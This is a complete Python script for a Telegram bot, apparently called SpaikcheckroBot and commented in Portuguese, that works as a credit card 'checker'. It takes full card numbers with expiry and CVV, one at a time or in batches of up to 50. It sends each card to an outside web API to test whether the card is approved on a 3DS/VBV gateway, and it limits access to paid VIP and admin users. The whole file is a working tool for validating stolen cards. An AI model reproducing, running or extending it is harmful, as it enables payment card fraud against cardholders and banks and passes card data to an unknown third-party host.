#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SpaikcheckroBot - Bot Telegram Checker 3DS
Comandos:
 /chk <cartão> - Verifica cartão único
 /mchk <lista> - Verifica até 50 cartões
Sistema de VIP/ADM/Grupo VIP incluso
Verificação de canal obrigatória: @SPAIKR_EPORT
"""

import os
import asyncio
import httpx
import time
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

# ================= CONFIG =================
BOT_TOKEN = os.getenv("BOT_TOKEN")  # export BOT_TOKEN antes de rodar
API_URL   = "https://spaikvbv.free.nf/api.php?lista={lista}"
GATEWAY   = "VBV PAGGAYBAK"
MAX_CONCURRENT = 5
CHANNEL_USERNAME = "SPAIKR_EPORT"  # só o @ do canal

# ================= CONTROLE VIP/ADM =================
vip_users = {}
adm_users = {}
vip_groups = {}

MY_ADMIN_ID = 7686883307  # seu ID já como ADM

# adiciona você como ADM permanente
adm_users[MY_ADMIN_ID] = float("inf")

def is_vip(user_id: int) -> bool:
    if user_id in vip_users and vip_users[user_id] > time.time():
        return True
    vip_users.pop(user_id, None)
    return False

def is_admin(user_id: int) -> bool:
    if user_id in adm_users and adm_users[user_id] > time.time():
        return True
    adm_users.pop(user_id, None)
    return False

def is_vip_group(chat_id: int) -> bool:
    if chat_id in vip_groups and vip_groups[chat_id] > time.time():
        return True
    vip_groups.pop(chat_id, None)
    return False

def add_vip(user_id: int, duration_sec: int):
    vip_users[user_id] = time.time() + duration_sec

def remove_vip(user_id: int):
    vip_users.pop(user_id, None)

def add_admin(user_id: int, duration_sec: int):
    adm_users[user_id] = time.time() + duration_sec

def remove_admin(user_id: int):
    adm_users.pop(user_id, None)

def add_vip_group(chat_id: int, duration_sec: int):
    vip_groups[chat_id] = time.time() + duration_sec

def remove_vip_group(chat_id: int):
    vip_groups.pop(chat_id, None)

# ================= FUNÇÕES AUXILIARES =================
def validar_formato_card(card: str) -> bool:
    partes = card.split("|")
    if len(partes) != 4 or not all(p.strip().isdigit() for p in partes):
        return False
    if not (1 <= int(partes[1]) <= 12):
        return False
    if len(partes[2]) not in (2, 4):
        return False
    if len(partes[3]) < 3 or len(partes[3]) > 4:
        return False
    return True

def mascarar_card(card: str) -> str:
    partes = card.split("|")
    bin = partes[0]
    mm = partes[1]
    yy = partes[2]
    masked_bin = bin[:6] + "*"*(len(bin)-10) + bin[-4:] if len(bin) > 10 else bin[:6] + "*"*(len(bin)-6)
    return f"{masked_bin}|{mm}|{yy}|{partes[3][:1]}***"

def extrair_lista_cartoes(texto: str) -> list:
    texto = texto.strip()
    if texto.startswith("/mchk") or texto.startswith(".mchk"):
        texto = texto[5:].strip()
    texto = texto.replace(",", "\n").replace(" ", "\n")
    linhas = texto.split("\n")
    return [linha.strip() for linha in linhas if "|" in linha]

async def api_check(card: str) -> dict:
    url = API_URL.format(lista=card)
    try:
        async with httpx.AsyncClient(timeout=30, verify=False) as cli:
            r = await cli.get(url)
            r.raise_for_status()
            body = r.text.strip()
    except Exception as e:
        return {"card": card, "status": "error", "msg": str(e), "approved": False, "raw": "", "elapsed": 0}
    approved = "APROVADA" in body.splitlines()[0].upper()
    return {"card": card, "approved": approved, "raw": body, "status": "ok", "msg": ""}

async def processar_lote(cartoes: list) -> list:
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    async def processar_um(card):
        async with sem:
            t1 = time.time()
            res = await api_check(card)
            res["elapsed"] = time.time() - t1
            return res
    return await asyncio.gather(*[processar_um(c) for c in cartoes])

def montar_mensagem_lote(resultados: list, tempo_total: float) -> str:
    total = len(resultados)
    aprovados = sum(1 for r in resultados if r.get("approved") and r.get("status") == "ok")
    falhas = sum(1 for r in resultados if r.get("status") != "ok")
    linhas = [f"📊 RESULTADO DO LOTE ({total} CARTÕES)\n"]
    linhas.append(f"✅ Aprovados: {aprovados} | ❌ Reprovados: {total - aprovados - falhas} | ⚠️ Erros: {falhas}\n")
    linhas.append("─"*40 + "\n")
    for r in resultados:
        card_masked = mascarar_card(r["card"])
        if r["status"] != "ok":
            linhas.append(f"⚠️ {card_masked} – ERRO: {r['msg'][:50]}\n")
        else:
            status = "✅" if r["approved"] else "❌"
            linhas.append(f"{status} {card_masked} – {'Aprovado' if r['approved'] else 'Reprovado'} ({r['elapsed']:.1f}s)\n")
    linhas.append("─"*40 + "\n")
    linhas.append(f"⏱️ Tempo total: {tempo_total:.1f}s")
    return "".join(linhas)

# ================= CHECAGEM DO CANAL =================
async def verificar_canal(user_id: int, bot) -> bool:
    try:
        chat_member = await bot.get_chat_member(f"@{CHANNEL_USERNAME}", user_id)
        if chat_member.status in ["member", "administrator", "creator"]:
            return True
        return False
    except:
        return False

# ================= HANDLERS =================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    entrou_canal = await verificar_canal(user_id, context.bot)
    if not entrou_canal:
        await update.message.reply_text(
            f"❌ Você precisa entrar no canal @SPAIKR_EPORT para usar o bot.\n"
            "Depois de entrar, envie /start novamente."
        )
        return
    msg = (
        "👋 Olá! Bem-vindo ao SpaikcheckroBot!\n\n"
        "📌 Comandos disponíveis:\n"
        "/chk <cartão> - Verificar cartão único\n"
        "/mchk <lista> - Verificar até 50 cartões\n"
    )
    await update.message.reply_text(msg)

async def chk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    entrou_canal = await verificar_canal(user_id, context.bot)
    if not entrou_canal:
        return await update.message.reply_text("❌ Entre no canal @SPAIKR_EPORT para usar este comando.")
    if not (is_vip(user_id) or is_admin(user_id) or is_vip_group(update.effective_chat.id)):
        return await update.message.reply_text("❌ Apenas VIP/ADM pode usar este comando.")
    if not context.args:
        return await update.message.reply_text("Uso: /chk 374769010858601|11|2027|938")
    card = context.args[0]
    if not validar_formato_card(card):
        return await update.message.reply_text("Formato inválido. Use: cc|mm|yy|cvv")
    t1 = time.time()
    res = await api_check(card)
    elapsed = time.time() - t1
    card_masked = mascarar_card(card)
    if res["approved"]:
        msg = f"✅ APROVADO ✅\n𝐂𝐚𝐫𝐝 ➜ {card_masked}\n𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➜ {GATEWAY}\n⏱️ {elapsed:.1f}s"
    else:
        msg = f"❌ REPROVADO ❌\n𝐂𝐚𝐫𝐝 ➜ {card_masked}\n𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➜ {GATEWAY}\n⏱️ {elapsed:.1f}s"
    await update.message.reply_text(msg)

async def mchk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    entrou_canal = await verificar_canal(user_id, context.bot)
    if not entrou_canal:
        return await update.message.reply_text("❌ Entre no canal @SPAIKR_EPORT para usar este comando.")
    if not (is_vip(user_id) or is_admin(user_id) or is_vip_group(update.effective_chat.id)):
        return await update.message.reply_text("❌ Apenas VIP/ADM pode usar este comando.")
    full_text = update.message.text
    cartoes = extrair_lista_cartoes(full_text)
    if not cartoes:
        return await update.message.reply_text("Nenhum cartão encontrado. Envie /mchk seguido da lista.")
    invalidos = [c for c in cartoes if not validar_formato_card(c)]
    validos = [c for c in cartoes if validar_formato_card(c)]
    if invalidos:
        await update.message.reply_text("⚠️ Cartões inválidos:\n" + "\n".join(invalidos))
        return
    if not (1 <= len(validos) <= 50):
        return await update.message.reply_text("❌ O lote deve ter 1 a 50 cartões.")
    await update.message.reply_text(f"⏳ Processando {len(validos)} cartões...")
    t_inicio = time.time()
    resultados = await processar_lote(validos)
    tempo_total = time.time() - t_inicio
    msg_longo = montar_mensagem_lote(resultados, tempo_total)
    max_len = 4000
    partes = [msg_longo[i:i+max_len] for i in range(0, len(msg_longo), max_len)]
    for idx, parte in enumerate(partes, 1):
        if len(partes) > 1:
            await update.message.reply_text(f"📌 Parte {idx}/{len(partes)}\n\n" + parte)
        else:
            await update.message.reply_text(parte)

# ================= MAIN =================
def main():
    if not BOT_TOKEN:
        print("Exporte BOT_TOKEN antes de rodar.")
        exit(1)
    app = Application.builder().token(BOT_TOKEN).build()
    # comandos principais
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("chk", chk))
    app.add_handler(CommandHandler("mchk", mchk))
    print("SpaikcheckroBot rodando. Ctrl+C para parar.")
    app.run_polling()

if __name__ == "__main__":
    main()
